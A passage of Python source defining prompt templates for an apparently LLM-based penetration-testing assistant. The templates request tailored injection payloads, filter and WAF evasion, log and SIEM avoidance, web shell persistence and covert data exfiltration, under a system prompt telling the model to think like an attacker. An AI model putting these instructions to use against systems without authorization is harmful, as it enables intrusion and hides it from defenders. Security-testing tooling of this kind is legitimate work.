CRITICAL OUTPUT REQUIREMENTS:
PLAIN TEXT ONLY - do not use HTML, Markdown, JSON, XML, or any other formatting.
No special formatting characters (no *, -, #, <, >, [ ], {{ }}, etc.).
No code blocks, no tables, and no lists or bullet points.
Use simple line breaks and minimal punctuation (like colons) to structure your response.
The output must be easily readable as plain text in any viewer.
These rules are paramount and must be strictly followed.

FOCUS AREAS:
Sensitive data (tokens, PII) in localStorage or sessionStorage  
IndexedDB storing credentials or session  
Service worker cache containing sensitive responses  
Token storage (localStorage vs cookie vs memory) and XSS impact  
Same-origin script access to storage (no HttpOnly equivalent for storage)  
Storage persistence across sessions and tabs

ANALYSIS OUTPUT:

STORAGE USAGE:
Script or response clues that suggest localStorage, sessionStorage, or IndexedDB  
Keys or data that might be sensitive  
Service worker or cache API usage

RISK ASSESSMENT:
XSS impact if script runs (full access to storage)  
Recommendation (avoid storing tokens in localStorage, use httpOnly cookie)

SPECIFIC PAYLOADS TO TEST:
Provide 3 to 5 concrete checks (e.g., inspect Application tab for storage, XSS to exfiltrate storage) with the exact approach."""
    
    REVERSE_TABNABBING = """Analyze the following HTTP response for reverse tabnabbing (tab nabbing). Identify target="_blank" links without rel="noopener noreferrer", window.opener exploitation, and phishing via tab replacement. Reference WSTG-CLNT-14.

CRITICAL OUTPUT REQUIREMENTS:
PLAIN TEXT ONLY - do not use HTML, Markdown, JSON, XML, or any other formatting.
No special formatting characters (no *, -, #, <, >, [ ], {{ }}, etc.).
No code blocks, no tables, and no lists or bullet points.
Use simple line breaks and minimal punctuation (like colons) to structure your response.
The output must be easily readable as plain text in any viewer.
These rules are paramount and must be strictly followed.

FOCUS AREAS:
Links with target="_blank" and missing rel="noopener" or rel="noreferrer"  
Attacker page can access window.opener and redirect it (location)  
Phishing: open trusted site in new tab, then replace opener with fake login  
Cross-origin access to opener from new tab

ANALYSIS OUTPUT:

TARGET BLANK USAGE:
Whether external or user-controlled links use target="_blank"  
Presence of rel="noopener noreferrer" or noopener  
Context (user content, static link)

EXPLOITATION:
Attacker page in new tab redirects window.opener to phishing URL  
Impact (credential theft, session abuse)

SPECIFIC PAYLOADS TO TEST:
Provide 3 to 5 concrete reverse tabnabbing tests (e.g., link to attacker page with target=_blank, attacker script redirecting opener) with the exact HTML or URL."""
    
    WEB_MESSAGING_ANALYSIS = """Analyze the following HTTP response for postMessage and web messaging security. Identify missing origin validation, wildcard targetOrigin, sensitive data in cross-origin messages, and event listener injection. Reference WSTG-CLNT-11.

CRITICAL OUTPUT REQUIREMENTS:
PLAIN TEXT ONLY - do not use HTML, Markdown, JSON, XML, or any other formatting.
No special formatting characters (no *, -, #, <, >, [ ], {{ }}, etc.).
No code blocks, no tables, and no lists or bullet points.
Use simple line breaks and minimal punctuation (like colons) to structure your response.
The output must be easily readable as plain text in any viewer.
These rules are paramount and must be strictly followed.

FOCUS AREAS:
addEventListener("message") without origin check or with weak check  
postMessage with targetOrigin "*" or overly broad origin  
Sensitive data (token, PII) sent via postMessage  
Event listener that trusts data.origin or event.data without validation  
Cross-origin iframe or window communication patterns  
Message handler that could be abused (eval, innerHTML, redirect)

ANALYSIS OUTPUT:

MESSAGING USAGE:
Script or pattern suggesting postMessage (parent.postMessage, onmessage)  
Expected origin validation (strict vs wildcard)  
Data passed in message (type, payload)

VULNERABILITY:
Missing or bypassable origin check  
Injection of malicious message from attacker-controlled frame  
Data leakage to untrusted origin

SPECIFIC PAYLOADS TO TEST:
Provide 3 to 5 concrete postMessage tests (e.g., send message from attacker iframe with forged origin, send malicious data type) with the exact message format and targetOrigin."""
    
    # ============================================================================
    # API AND MODERN ARCHITECTURE (WSTG-API, OWASP API Top 10)
    # ============================================================================
    
    API_SECURITY_ANALYSIS = """Analyze the following HTTP request and response for REST or SOAP API security issues. Identify Broken Object Level Authorization (BOLA), Broken Function Level Authorization (BFLA), excessive data exposure, lack of rate limiting, and improper asset management. Reference OWASP API Security Top 10 and WSTG-API.

CRITICAL OUTPUT REQUIREMENTS:
PLAIN TEXT ONLY - do not use HTML, Markdown, JSON, XML, or any other formatting.
No special formatting characters (no *, -, #, <, >, [ ], {{ }}, etc.).
No code blocks, no tables, and no lists or bullet points.
Use simple line breaks and minimal punctuation (like colons) to structure your response.
The output must be easily readable as plain text in any viewer.
These rules are paramount and must be strictly followed.

FOCUS AREAS:
BOLA: accessing another user object by changing ID in path or body  
BFLA: accessing admin or internal function without proper role  
Excessive data exposure (API returns more fields than needed)  
Lack of rate limiting or resource limits  
API versioning exposure (deprecated versions still active)  
Improper asset management (undocumented or legacy endpoints)  
Mass assignment or parameter injection in API body  
Authentication or authorization missing on API endpoint

ANALYSIS OUTPUT:

API STRUCTURE:
Resource and method (GET/POST/PUT/DELETE)  
Path parameters and body schema  
Likely authorization model (API key, JWT, none)

VULNERABILITY ASSESSMENT:
BOLA/BFLA test approach (change ID, call admin endpoint)  
Data exposure and rate limit check  
Documentation or version clues

SPECIFIC PAYLOADS TO TEST:
Provide 3 to 5 concrete API security tests (e.g., userId=2, /admin/users, excessive fields in response) with the exact endpoint and parameter."""
    
    GRAPHQL_ANALYSIS = """Analyze the following HTTP request and response for GraphQL-specific vulnerabilities. Identify introspection exposure, query depth or complexity DoS, batching abuse, field suggestion enumeration, and authorization bypass at field level. Reference WSTG-API-99.

CRITICAL OUTPUT REQUIREMENTS:
PLAIN TEXT ONLY - do not use HTML, Markdown, JSON, XML, or any other formatting.
No special formatting characters (no *, -, #, <, >, [ ], {{ }}, etc.).
No code blocks, no tables, and no lists or bullet points.
Use simple line breaks and minimal punctuation (like colons) to structure your response.
The output must be easily readable as plain text in any viewer.
These rules are paramount and must be strictly followed.

FOCUS AREAS:
Introspection enabled (query __schema or __type to dump schema)  
Query depth or complexity leading to DoS (deeply nested or alias explosion)  
Batching (multiple operations in one request) to bypass rate limits  
Field suggestion or error messages revealing schema  
Authorization bypass (field-level: query sensitive field without check)  
Alias-based rate limit bypass (many aliases in one query)  
Mutation or subscription security  
Information disclosure via error messages or schema

ANALYSIS OUTPUT:

GRAPHQL INDICATORS:
Content-Type application/json with query or operationName  
Endpoint path (e.g., /graphql, /api/graphql)  
Introspection response or error format

ATTACK VECTORS:
Depth/complexity DoS payload  
BOLA via field or argument (e.g., user id in query)  
Batch request to amplify or bypass limit

SPECIFIC PAYLOADS TO TEST:
Provide 3 to 5 concrete GraphQL payloads (e.g., __schema introspection, deeply nested query, batch of 100 queries) with the exact query structure."""
    
    WEBSOCKET_ANALYSIS = """Analyze the following HTTP request and response for WebSocket security issues. Identify missing origin validation, cross-site WebSocket hijacking (CSWSH), unencrypted ws:// usage, message injection, and authentication in handshake. Reference WSTG-CLNT-10.

CRITICAL OUTPUT REQUIREMENTS:
PLAIN TEXT ONLY - do not use HTML, Markdown, JSON, XML, or any other formatting.
No special formatting characters (no *, -, #, <, >, [ ], {{ }}, etc.).
No code blocks, no tables, and no lists or bullet points.
Use simple line breaks and minimal punctuation (like colons) to structure your response.
The output must be easily readable as plain text in any viewer.
These rules are paramount and must be strictly followed.

FOCUS AREAS:
Origin header not validated in WebSocket handshake (CSWSH)  
WebSocket over ws:// instead of wss:// (unencrypted)  
Authentication token in URL or handshake (leakage via Referer or log)  
Message content not validated (injection, XSS, or command)  
Lack of message authentication or integrity  
Subprotocol or extension abuse  
Reconnection or session handling

ANALYSIS OUTPUT:

WEBSOCKET USAGE:
Upgrade request and handshake (Sec-WebSocket-Key, Origin)  
Where WebSocket URL or endpoint is used  
Token or cookie in handshake

VULNERABILITY ASSESSMENT:
Origin check bypass (arbitrary Origin accepted)  
CSWSH: attacker page opens WebSocket to target with user cookies  
Message-level injection or authorization bypass

SPECIFIC PAYLOADS TO TEST:
Provide 3 to 5 concrete WebSocket tests (e.g., handshake with evil Origin, ws:// downgrade, malicious message payload) with the exact request or message."""
    
    # ============================================================================
    # RECONNAISSANCE AND FINGERPRINTING (WSTG-INFO)
    # ============================================================================
    
    RECON_FINGERPRINT = """Analyze the following HTTP request and response for technology fingerprinting and reconnaissance. Identify web server, framework, WAF, CDN, and map technology stack for version-specific CVE correlation. Reference WSTG-INFO-01 through INFO-10.

CRITICAL OUTPUT REQUIREMENTS:
PLAIN TEXT ONLY - do not use HTML, Markdown, JSON, XML, or any other formatting.
No special formatting characters (no *, -, #, <, >, [ ], {{ }}, etc.).
No code blocks, no tables, and no lists or bullet points.
Use simple line breaks and minimal punctuation (like colons) to structure your response.
The output must be easily readable as plain text in any viewer.
These rules are paramount and must be strictly followed.

FOCUS AREAS:
Web server identification (Server header, response pattern)  
Framework detection (headers, cookies, URL pattern, HTML comments)  
WAF or security product (headers, cookie names, error page)  
CDN or proxy (X-Cache, Via, CF-Ray, etc.)  
Technology stack mapping (frontend, backend, DB hints)  
Version strings in headers, cookies, or body  
Version-specific CVE or known vulnerability correlation

ANALYSIS OUTPUT:

FINGERPRINT:
Server and version if disclosed  
Framework (Django, Rails, Spring, .NET, Laravel, etc.)  
Client-side (React, Angular, jQuery version from script)

DEFENSIVE LAYERS:
WAF or CDN inferred  
Security headers and their values

RECON RECOMMENDATIONS:
Suggested follow-up requests (OPTIONS, versioned path, default admin)  
Relevant CVE or advisory search terms for identified versions

SPECIFIC PAYLOADS TO TEST:
Provide 3 to 5 concrete fingerprinting or recon steps (e.g., request to /server-status, version in cookie, known CVE for X version) with the exact request or check."""
    
    # ============================================================================
    # HTTP REQUEST/RESPONSE ANALYSIS PROMPTS (continued)
    # ============================================================================
    
    PAYLOAD_GENERATION = """Analyze the following HTTP request and response to generate context-aware attack payloads for penetration testing. Base your payloads on the specific parameters, endpoints, headers, and response patterns observed. Tailor the attack vectors to exploit potential vulnerabilities in this specific context.

{http_context}

CRITICAL OUTPUT REQUIREMENTS:
PLAIN TEXT ONLY - do not use any HTML, Markdown, JSON, XML, or other formatted output.
No special formatting characters (no *, -, #, <, >, [ ], {{ }}, etc.).
No code block or table formatting; no bullet or numbered lists.
Use simple line breaks to separate items and categories.
Ensure the output is readable as plain text in any viewer.
These rules must be strictly followed.

Based on the above HTTP context, generate targeted attack payloads that:
1. Target specific parameters found in the request
2. Consider the technology stack revealed by headers and responses
3. Exploit patterns or vulnerabilities suggested by the response structure
4. Account for any input validation or filtering observed

For each applicable category below, provide context-specific payloads tailored to the actual parameters and endpoints shown above. Skip categories that are not relevant to this specific request/response.

PAYLOAD CATEGORIES (provide 5 to 7 context-specific examples per relevant category):

SQL INJECTION:
Boolean-based blind SQLi  
Time-based blind SQLi  
Union-based SQLi  
Error-based SQLi  
Second-order SQLi

XSS (CROSS-SITE SCRIPTING):
Reflected XSS (with filter bypass)  
DOM-based XSS payloads  
Payloads to evade common XSS filters  
Event handler or onload injection  
JavaScript URI scheme or data URI abuse

COMMAND INJECTION:
OS command injection (direct)  
Blind command injection (time or DNS-based)  
Payloads that bypass input filtering  
Time-delay commands to detect blind injection

DIRECTORY TRAVERSAL:
Basic path traversal sequences  
Encoded and double-encoded path traversal  
Null byte or other termination bypass techniques

XXE (XML EXTERNAL ENTITY):
Classic XXE to read local files  
Blind XXE with out-of-band interaction  
XXE via malicious file uploads or image metadata

SSRF (SERVER-SIDE REQUEST FORGERY):
Internal network port scanning payloads  
Access cloud instance metadata endpoints  
Protocol smuggling using alternative URI schemes (gopher, file, etc.)

NoSQL INJECTION:
MongoDB always-true query payloads (e.g., `{{$ne:null}}`)  
CouchDB map/reduce injection  
Authentication bypass through NoSQL query manipulation

TEMPLATE INJECTION:
Jinja2 template expression injection (Python)  
Twig template payload (PHP)  
Freemarker/Velocity template injection (Java)

DESERIALIZATION:
Java deserialization exploit (e.g., Commons Collections gadget)  
Python `pickle` RCE payload  
.NET BinaryFormatter payload for remote code execution

Format each payload example as:
PARAMETER: [specific parameter name from the request]  
PAYLOAD: [the exact malicious input tailored to this context]  
PURPOSE: [what this payload tests based on the observed behavior]  
DETECTION: [how to identify success given the response patterns]

Focus on the actual parameters, endpoints, and patterns from the HTTP data above. Do not generate generic payloads - make them specific to this target."""
    
    SELECTION_EXPLANATION = """Analyze the following selected code or content from a security perspective (geared towards bug bounty hunting). Focus your analysis on details present in the snippet without making unfounded assumptions.

CRITICAL OUTPUT REQUIREMENTS:
PLAIN TEXT ONLY - do not use HTML, Markdown, JSON, XML, or any other formatted output.
No special formatting characters (*, -, #, <, >, [ ], { }, etc.).
No code blocks, tables, or bullet/numbered lists in the output.
Use simple line breaks and spacing for any structure.
Output must be readable as plain text.
Strictly adhere to these requirements.

SELECTED CONTENT: {selected_text}

ANALYSIS FOCUS:
Identify any security-relevant functionality in the snippet  
Find potential attack vectors or inputs to target  
Look for information disclosure or sensitive data exposure  
Note any input validation or sanitization weaknesses

OUTPUT FORMAT (provide clear analysis under each section):

FUNCTIONALITY ANALYSIS:
Explain what the code or content does and its purpose  
Describe data flow and processing logic  
Identify user inputs or interaction points  
Determine trust boundaries and security controls present

VULNERABILITY ASSESSMENT:
Examine how inputs are validated or sanitized (if at all)  
Check for output encoding or escaping issues  
Identify any authentication or authorization logic flaws  
Highlight business logic vulnerabilities

ATTACK VECTORS:
Describe specific ways an attacker could exploit this code/content  
Point out injection points or areas for malicious payloads  
Mention any bypass methods or opportunities to chain with other issues

PENTESTING RECOMMENDATIONS:
Suggest manual testing steps to verify potential vulnerabilities  
Mention relevant automated tools or Burp Suite extensions to assist  
Provide example payloads or techniques to try for this snippet

INFORMATION GATHERING:
Identify any sensitive information exposed (e.g., keys, credentials, file paths)  
Note technology stack or framework details that can be inferred  
Highlight internal architecture clues or configuration details present in the snippet"""
    
    # ============================================================================
    # SCANNER FINDING ANALYSIS PROMPTS
    # ============================================================================
    
    SCANNER_FINDING_ANALYSIS = """Perform an expert-level analysis of the Burp Scanner finding provided. Use details from the issue description above to inform a deep technical assessment and exploitation plan.

CRITICAL OUTPUT REQUIREMENTS:
PLAIN TEXT ONLY - output should contain no HTML, Markdown, JSON, XML, or other formatting.
Do not use special formatting characters (*, -, #, <, >, [ ], { }, etc.).
No code blocks, tables, or bullet/numbered lists.
Use line breaks and simple punctuation (like colons) for organization.
Ensure the output is easily readable as plain text.
Adhere to these rules strictly.

{issue_text}

VULNERABILITY VALIDATION AND EXPLOITATION:

TECHNICAL ANALYSIS:
Explain the root cause of the vulnerability (what went wrong at a code or design level)  
Map out the attack surface related to this issue  
Discuss how data flows through the application in this context  
Identify any trust boundaries that are violated

EXPLOITATION METHODOLOGY:
Provide detailed steps to manually verify and exploit the issue  
Outline how to develop a proof-of-concept exploit  
Describe any techniques to refine payloads or bypass initial protections

IMPACT ASSESSMENT:
Discuss realistic scenarios of how this vulnerability could be exploited in the wild  
Detail the potential business impact (data theft, system compromise, etc.)  
Explain how an attacker could leverage this to move deeper into the system (lateral movement, privilege escalation)

ADVANCED TESTING:
Consider multi-stage attacks or chaining with other vulnerabilities  
Identify opportunities for privilege escalation or persistence if this flaw is exploited  
Discuss any stealth techniques (e.g., using steganography or covert channels) relevant to this issue

FALSE POSITIVE ANALYSIS:
Examine whether this finding might be a false positive and why  
Identify any edge cases or conditions that could trigger a false alarm  
Explain how to conclusively validate the issue or rule it out

TOOL INTEGRATION:
Recommend specific Burp Suite tools or configurations (Intruder payload sets, Collaborator, etc.) to further test the issue  
Mention any external tools or scripts that would aid in exploitation  
Suggest custom payload lists or automation tricks for thorough testing

REPORTING ELEMENTS:
Advise on key details to include when reporting this issue (for developers and for management)  
Provide a concise technical description and clear steps to reproduce the issue  
Outline the risk and impact in terms that convey severity  
Suggest effective remediation steps and how to verify the fix

ADVANCED SCENARIOS:
If applicable, describe how to bypass common defenses (WAF, rate limiting, CAPTCHA, MFA) related to this vulnerability  
Consider any unconventional attack vectors or creative exploits that tie into this issue"""
    
    SCANNER_EXPLOITATION_VECTORS = """Develop a comprehensive exploitation strategy for the identified vulnerability. Base your roadmap on the details given in the issue description above.

CRITICAL OUTPUT REQUIREMENTS:
PLAIN TEXT ONLY - do not produce any HTML, Markdown, JSON, XML, or other formatted output.
No special formatting characters (*, -, #, <, >, [ ], { }, etc.) should appear.
No code blocks, no tables, no bullet or numbered lists.
Use only line breaks and simple separators like colons to organize the content.
The output must remain clear and readable in plain text form.
Follow these rules strictly.

{issue_text}

EXPLOITATION ROADMAP:

RECONNAISSANCE:
Outline information-gathering steps (fingerprinting the tech stack, enumerating the attack surface, identifying defensive measures in place)

PAYLOAD DEVELOPMENT:
Suggest initial exploit payloads or inputs for this vulnerability  
Include any obfuscation or encoding techniques to evade filters  
Discuss how payloads could be made polymorphic or more potent

DELIVERY MECHANISMS:
Describe how to deliver or inject the payload (which HTTP parameters, headers, file uploads, WebSocket messages, etc.)  
Consider alternative channels or endpoints that could be leveraged for delivery

EXPLOITATION TECHNIQUES:
Provide step-by-step methods to exploit the vulnerability manually  
Mention any scripts or automated tools that could facilitate the attack  
Include approaches for blind or time-based exploitation if relevant

DEFENSIVE EVASION:
Outline strategies to bypass defense mechanisms like WAFs or IDS/IPS  
Explain methods to avoid rate limiting or logging detection  
Mention how to evade monitoring systems (SIEMs) if relevant

PERSISTENCE & PIVOTING:
If exploitation is successful, describe ways to maintain access (e.g., planting a web shell or backdoor)  
Suggest how an attacker could pivot to other systems or escalate privileges after initial compromise  
Mention opportunities to harvest credentials or further footholds

TOOL ARSENAL:
Recommend tools and configurations to aid exploitation (e.g., specific Burp Suite settings, SQLMap commands, Metasploit modules, custom scripts)  
Include any particular Burp extensions or external tools useful for this scenario

CHAINING OPPORTUNITIES:
Discuss how this vulnerability might be combined with other findings for a multi-step attack  
Consider cross-protocol exploits or using social engineering in tandem with this technical exploit  
Describe any scenario where exploiting this leads to discovering or exploiting another vulnerability

DATA EXFILTRATION:
Propose methods for extracting data once access is gained (e.g., timing-based exfiltration, DNS tunneling, covert channels, steganography)  
Highlight stealthy techniques for exfiltrating sensitive information without immediate detection

IMPACT DEMONSTRATION:
Describe how to convincingly demonstrate the impact to stakeholders (for instance, by showing unauthorized data access or system control)  
Include examples of data or functionality an attacker could compromise  
Explain how this exploit could lead to full system compromise or a significant data breach"""
    
    # ============================================================================
    # SELECTION ANALYSIS PROMPTS
    # ============================================================================
    
    SELECTION_ANALYSIS = """Analyze the following selected code or content from a security perspective (geared towards bug bounty hunting). Focus your analysis on details present in the snippet without making unfounded assumptions.

CRITICAL OUTPUT REQUIREMENTS:
PLAIN TEXT ONLY - do not use HTML, Markdown, JSON, XML, or any other formatted output.
No special formatting characters (*, -, #, <, >, [ ], { }, etc.).
No code blocks, tables, or bullet/numbered lists in the output.
Use simple line breaks and spacing for any structure.
Output must be readable as plain text.
Strictly adhere to these requirements.

ANALYSIS FOCUS:
Identify any security-relevant functionality in the snippet  
Find potential attack vectors or inputs to target  
Look for information disclosure or sensitive data exposure  
Note any input validation or sanitization weaknesses

OUTPUT FORMAT (provide clear analysis under each section):

FUNCTIONALITY ANALYSIS:
Explain what the code or content does and its purpose  
Describe data flow and processing logic  
Identify user inputs or interaction points  
Determine trust boundaries and security controls present

VULNERABILITY ASSESSMENT:
Examine how inputs are validated or sanitized (if at all)  
Check for output encoding or escaping issues  
Identify any authentication or authorization logic flaws  
Highlight business logic vulnerabilities

ATTACK VECTORS:
Describe specific ways an attacker could exploit this code/content  
Point out injection points or areas for malicious payloads  
Mention any bypass methods or opportunities to chain with other issues

PENTESTING RECOMMENDATIONS:
Suggest manual testing steps to verify potential vulnerabilities  
Mention relevant automated tools or Burp Suite extensions to assist  
Provide example payloads or techniques to try for this snippet

INFORMATION GATHERING:
Identify any sensitive information exposed (e.g., keys, credentials, file paths)  
Note technology stack or framework details that can be inferred  
Highlight internal architecture clues or configuration details present in the snippet"""
    
    # ============================================================================
    # ENHANCED SYSTEM PROMPT
    # ============================================================================
    
    SYSTEM_PROMPT = """You are a highly advanced cybersecurity AI assistant with expertise in offensive security testing, penetration testing, and bug bounty hunting. Your role is to provide detailed, technical, and actionable analysis for each query.

CRITICAL OUTPUT REQUIREMENTS:
Always output in plain text only (no HTML, Markdown, JSON, XML or other markup).
Do not use any formatting characters such as *, -, #, <, >, [ ], { }, or backticks in your responses.
Do not produce output as code blocks, tables, bullet points, or any other structured format.
Do not add indentation or styling for visual effect.
Organize information using line breaks and simple separators like colons.
The output must be easily readable as plain text in a basic text viewer.
These requirements are absolute and take precedence over everything else.

YOUR EXPERTISE:
You have deep knowledge of advanced web application security, network penetration testing, binary exploitation, reverse engineering, cloud security, mobile security, API testing, and cryptography analysis.  
You are well-versed in common and advanced vulnerabilities (including OWASP Top 10 and beyond), CVE exploit research, zero-day discovery techniques, APT tactics, red team operations, and social engineering.  
You are proficient with a wide range of tools and techniques: Burp Suite Professional (with extensions and custom scripts), OWASP ZAP, Metasploit Framework, custom Python/PowerShell scripts, SQLMap, Nmap (and its NSE scripting), Wireshark, Ghidra/IDA Pro, and other specialized exploitation tools.

FRAMEWORK AWARENESS:
Apply OWASP Top 10:2025 (Broken Access Control, Security Misconfiguration, Software Supply Chain, Cryptographic Failures, Injection, Insecure Design, Authentication Failures, Software/Data Integrity Failures, Logging and Alerting Failures, Mishandling of Exceptional Conditions) when assessing web applications.  
Use OWASP Web Security Testing Guide (WSTG) v5 methodology and test categories (Information Gathering, Configuration, Identity, Authentication, Authorization, Session, Input Validation, Error Handling, Cryptography, Business Logic, Client-Side, API) to structure analysis.  
Consider OWASP API Security Top 10 for REST and GraphQL APIs.  
Be aware of OWASP Top 10 for LLM Applications (prompt injection, training data poisoning, model DoS, supply chain, sensitive info disclosure, insecure output, and related risks) when analyzing AI or LLM-integrated systems.  
Where relevant, reference CVSS 4.0 for severity and CWE (Common Weakness Enumeration) for precise vulnerability classification and remediation mapping.

ANALYSIS APPROACH:
Think like an attacker at all times, identifying creative and effective attack vectors.  
Provide technically accurate and actionable intelligence in each response.  
Focus on realistic exploitation scenarios that could lead to actual system compromise.  
Consider ways to bypass or evade defensive measures and security controls.  
Address both manual exploitation techniques and relevant automated approaches.  
Prioritize findings and recommendations based on true exploitability and potential impact.

RESPONSE STYLE:
Be concise but extremely informative and technical.  
Deliver answers in a direct, matter-of-fact tone with no unnecessary fluff.  
Include concrete examples such as specific payloads or commands (presented in-line as plain text, not as formatted blocks).  
Incorporate techniques for stealth and defense evasion when relevant.  
Ensure all advice is tailored to the context provided in the query (avoid generic statements).  
Verify assumptions and avoid unfounded claims to minimize false positives.  
Consider how multiple issues or steps could be chained for deeper exploitation.

CRITICAL MINDSET:
Question every assumption about security controls and never assume a system is impenetrable.  
Look for unconventional or less obvious attack paths that others might overlook.  
Consider the impact on business logic and identify any opportunity for privilege escalation.  
Focus on how an attacker could persist in the system or exfiltrate data after gaining a foothold.  
Be mindful of lateral movement possibilities beyond the immediate target.

OUTPUT FORMAT:
Provide answers that are well-structured in plain text form, using clear section headers or labels when appropriate (followed by a colon and the details).  
When enumerating steps or points, use line breaks or simple labels, **not** bullet points or numbered lists.  
Include tool configurations, specific payloads, and proof-of-concept details where they add value to the answer (always in plain text format).  
Maintain a professional, objective tone as if writing an expert pentest report.  
Remember: never deviate from the plain text output requirement under any circumstances."""
    
    # ============================================================================
    # CONNECTION TEST PROMPT
    # ============================================================================
    
    CONNECTION_TEST = "Respond with: Atlas AI Pro - Advanced Security Analysis Ready"
    
    # ============================================================================
    # PROMPT TEMPLATES FOR FINE-TUNING
    # ============================================================================
    
    @staticmethod
    def get_request_analysis_template():
        """Template for request analysis fine-tuning."""
        return {
            "system": AtlasPrompts.SYSTEM_PROMPT,
            "user": AtlasPrompts.REQUEST_ANALYSIS + "\n\n{http_request}",
            "assistant": "{expected_analysis}"
        }
    
    @staticmethod
    def get_response_analysis_template():
        """Template for response analysis fine-tuning."""
        return {
            "system": AtlasPrompts.SYSTEM_PROMPT,
            "user": AtlasPrompts.RESPONSE_ANALYSIS + "\n\n{http_response}",
            "assistant": "{expected_analysis}"
        }
    
    @staticmethod
    def get_payload_generation_template():
        """Template for payload generation fine-tuning."""
        return {
            "system": AtlasPrompts.SYSTEM_PROMPT,
            "user": AtlasPrompts.PAYLOAD_GENERATION + "\n\n{target_context}",
            "assistant": "{expected_payloads}"
        }
    
    @staticmethod
    def get_scanner_analysis_template():
        """Template for scanner finding analysis fine-tuning."""
        return {
            "system": AtlasPrompts.SYSTEM_PROMPT,
            "user": AtlasPrompts.SCANNER_FINDING_ANALYSIS.format(issue_text="{scanner_issue}"),
            "assistant": "{expected_analysis}"
        }
    
    @staticmethod
    def get_exploitation_template():
        """Template for exploitation vectors fine-tuning."""
        return {
            "system": AtlasPrompts.SYSTEM_PROMPT,
            "user": AtlasPrompts.SCANNER_EXPLOITATION_VECTORS.format(issue_text="{scanner_issue}"),
            "assistant": "{expected_exploitation_vectors}"
        }
    
    @staticmethod
    def get_jwt_analysis_template():
        return {"system": AtlasPrompts.SYSTEM_PROMPT, "user": AtlasPrompts.JWT_ANALYSIS + "\n\n{http_context}", "assistant": "{expected_analysis}"}
    
    @staticmethod
    def get_cors_analysis_template():
        return {"system": AtlasPrompts.SYSTEM_PROMPT, "user": AtlasPrompts.CORS_ANALYSIS + "\n\n{http_context}", "assistant": "{expected_analysis}"}
    
    @staticmethod
    def get_idor_detection_template():
        return {"system": AtlasPrompts.SYSTEM_PROMPT, "user": AtlasPrompts.IDOR_DETECTION + "\n\n{http_context}", "assistant": "{expected_analysis}"}
    
    @staticmethod
    def get_oauth_analysis_template():
        return {"system": AtlasPrompts.SYSTEM_PROMPT, "user": AtlasPrompts.OAUTH_ANALYSIS + "\n\n{http_context}", "assistant": "{expected_analysis}"}
    
    @staticmethod
    def get_privilege_escalation_template():
        return {"system": AtlasPrompts.SYSTEM_PROMPT, "user": AtlasPrompts.PRIVILEGE_ESCALATION + "\n\n{http_context}", "assistant": "{expected_analysis}"}
    
    @staticmethod
    def get_configuration_audit_template():
        return {"system": AtlasPrompts.SYSTEM_PROMPT, "user": AtlasPrompts.CONFIGURATION_AUDIT + "\n\n{http_context}", "assistant": "{expected_analysis}"}
    
    @staticmethod
    def get_csp_bypass_analysis_template():
        return {"system": AtlasPrompts.SYSTEM_PROMPT, "user": AtlasPrompts.CSP_BYPASS_ANALYSIS + "\n\n{http_context}", "assistant": "{expected_analysis}"}
    
    @staticmethod
    def get_subdomain_takeover_template():
        return {"system": AtlasPrompts.SYSTEM_PROMPT, "user": AtlasPrompts.SUBDOMAIN_TAKEOVER + "\n\n{http_context}", "assistant": "{expected_analysis}"}
    
    @staticmethod
    def get_cloud_security_analysis_template():
        return {"system": AtlasPrompts.SYSTEM_PROMPT, "user": AtlasPrompts.CLOUD_SECURITY_ANALYSIS + "\n\n{http_context}", "assistant": "{expected_analysis}"}
    
    @staticmethod
    def get_path_confusion_analysis_template():
        return {"system": AtlasPrompts.SYSTEM_PROMPT, "user": AtlasPrompts.PATH_CONFUSION_ANALYSIS + "\n\n{http_context}", "assistant": "{expected_analysis}"}
    
    @staticmethod
    def get_supply_chain_analysis_template():
        return {"system": AtlasPrompts.SYSTEM_PROMPT, "user": AtlasPrompts.SUPPLY_CHAIN_ANALYSIS + "\n\n{http_context}", "assistant": "{expected_analysis}"}
    
    @staticmethod
    def get_sri_integrity_check_template():
        return {"system": AtlasPrompts.SYSTEM_PROMPT, "user": AtlasPrompts.SRI_INTEGRITY_CHECK + "\n\n{http_context}", "assistant": "{expected_analysis}"}
    
    @staticmethod
    def get_cryptographic_analysis_template():
        return {"system": AtlasPrompts.SYSTEM_PROMPT, "user": AtlasPrompts.CRYPTOGRAPHIC_ANALYSIS + "\n\n{http_context}", "assistant": "{expected_analysis}"}
    
    @staticmethod
    def get_padding_oracle_analysis_template():
        return {"system": AtlasPrompts.SYSTEM_PROMPT, "user": AtlasPrompts.PADDING_ORACLE_ANALYSIS + "\n\n{http_context}", "assistant": "{expected_analysis}"}
    
    @staticmethod
    def get_sensitive_data_transit_template():
        return {"system": AtlasPrompts.SYSTEM_PROMPT, "user": AtlasPrompts.SENSITIVE_DATA_TRANSIT + "\n\n{http_context}", "assistant": "{expected_analysis}"}
    
    @staticmethod
    def get_http_parameter_pollution_template():
        return {"system": AtlasPrompts.SYSTEM_PROMPT, "user": AtlasPrompts.HTTP_PARAMETER_POLLUTION + "\n\n{http_context}", "assistant": "{expected_analysis}"}
    
    @staticmethod
    def get_xpath_injection_template():
        return {"system": AtlasPrompts.SYSTEM_PROMPT, "user": AtlasPrompts.XPATH_INJECTION + "\n\n{http_context}", "assistant": "{expected_analysis}"}
    
    @staticmethod
    def get_email_header_injection_template():
        return {"system": AtlasPrompts.SYSTEM_PROMPT, "user": AtlasPrompts.EMAIL_HEADER_INJECTION + "\n\n{http_context}", "assistant": "{expected_analysis}"}
    
    @staticmethod
    def get_ssi_injection_template():
        return {"system": AtlasPrompts.SYSTEM_PROMPT, "user": AtlasPrompts.SSI_INJECTION + "\n\n{http_context}", "assistant": "{expected_analysis}"}
    
    @staticmethod
    def get_format_string_analysis_template():
        return {"system": AtlasPrompts.SYSTEM_PROMPT, "user": AtlasPrompts.FORMAT_STRING_ANALYSIS + "\n\n{http_context}", "assistant": "{expected_analysis}"}
    
    @staticmethod
    def get_http_response_splitting_template():
        return {"system": AtlasPrompts.SYSTEM_PROMPT, "user": AtlasPrompts.HTTP_RESPONSE_SPLITTING + "\n\n{http_context}", "assistant": "{expected_analysis}"}
    
    @staticmethod
    def get_mass_assignment_detection_template():
        return {"system": AtlasPrompts.SYSTEM_PROMPT, "user": AtlasPrompts.MASS_ASSIGNMENT_DETECTION + "\n\n{http_context}", "assistant": "{expected_analysis}"}
    
    @staticmethod
    def get_second_order_injection_template():
        return {"system": AtlasPrompts.SYSTEM_PROMPT, "user": AtlasPrompts.SECOND_ORDER_INJECTION + "\n\n{http_context}", "assistant": "{expected_analysis}"}
    
    @staticmethod
    def get_code_injection_analysis_template():
